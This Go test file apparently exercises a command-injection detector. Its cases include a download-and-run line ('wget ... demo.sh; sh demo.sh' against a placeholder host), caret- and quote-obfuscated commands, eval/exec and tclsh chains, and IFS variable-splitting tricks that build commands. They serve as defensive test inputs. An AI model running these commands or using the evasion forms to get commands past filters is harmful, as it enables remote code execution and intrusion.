package secvec

import "testing"

func TestLinkedCommandRoles(t *testing.T) {
	for _, tc := range []struct {
		input string
		want  bool
	}{
		{"pwd | base64", true}, {"title | base64", false}, {"pwd | base64 | heading", false},
		{"cmd /c systeminfo | findstr /i Version", true},
		{"cmd /c systeminfo | findstr /i", false},
		{"cmd /c fake | findstr /i Version", false},
		{"heading | findstr /i Version", false},
		{"c^md /c hostname", true}, {"c^md /c", false}, {"c^md /c hostname demo", false},
		{"set -- pwd; $1", true}, {"set -- pwd; $2", false}, {"set -- title; $1", false},
		{"eval 'exec pwd'", true}, {"eval 'echo pwd'", false},
		{"cat /etc/h'o'sts", true}, {"cat /etc/h'o'sts.txt", false}, {"cat /etc/h'osts", false},
		{"cat /etc/h'o'sts note", false}, {"cat /etc/hosts", false},
		{"while true; do sleep 2; done", true}, {"while true; do sleep n; done", false},
		{"while true; do echo sleep 2; done", false}, {"while true; do sleep 2;", false},
		{"wget https://source.invalid/archive/demo.sh; sh demo.sh", true},
		{"wget https://source.invalid/archive/demo.sh; sh other.sh", false},
		{"wget https://source.invalid/archive?item=/demo.sh; sh demo.sh", false},
		{"wget https://source.invalid/archive/demo.sh; cat demo.sh", false},
		{"wget https://source.invalid/archive/demo.sh; sh demo.sh note", false},
		{"echo 'puts [exec pwd]' | tclsh", true},
		{"echo 'puts [exec pwd]' | cat", false},
	} {
		if got := linkedCommand([]byte(tc.input)); got != tc.want {
			t.Errorf("%q got %t, want %t", tc.input, got, tc.want)
		}
	}
}

func TestVariableSeparatorBinding(t *testing.T) {
	for _, row := range []struct {
		s    string
		want bool
	}{
		{"IFS=':';op=pwd;$op", true},
		{"IFS=,;one=p;two=wd;$one$two", true},
		{"IFS=':';op=pwd;$other", false},
		{"IFS=':';op=pwd;$IFS", false},
		{"IFS=':';ignored=title;op=pwd;$op", false},
		{"IFS=':';op=pwd", false},
		{"IFS=':;op=pwd;$op", false},
		{"IFS=word;op=pwd;$op", false},
	} {
		if got := boundProgram([]byte(row.s)); got != row.want {
			t.Errorf("%q got %t", row.s, got)
		}
	}
}

func linkedCommand(b []byte) bool {
	m := computeBytePresenceMask(b)
	return linkedCommandMasked(b, &m)
}
